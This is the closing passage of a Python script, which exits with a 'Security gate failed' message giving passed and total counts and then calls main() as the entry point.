                    sys.exit(f"Security gate failed for {n}: {info['passed']}/{info['total']}")


if __name__ == "__main__":
    main()
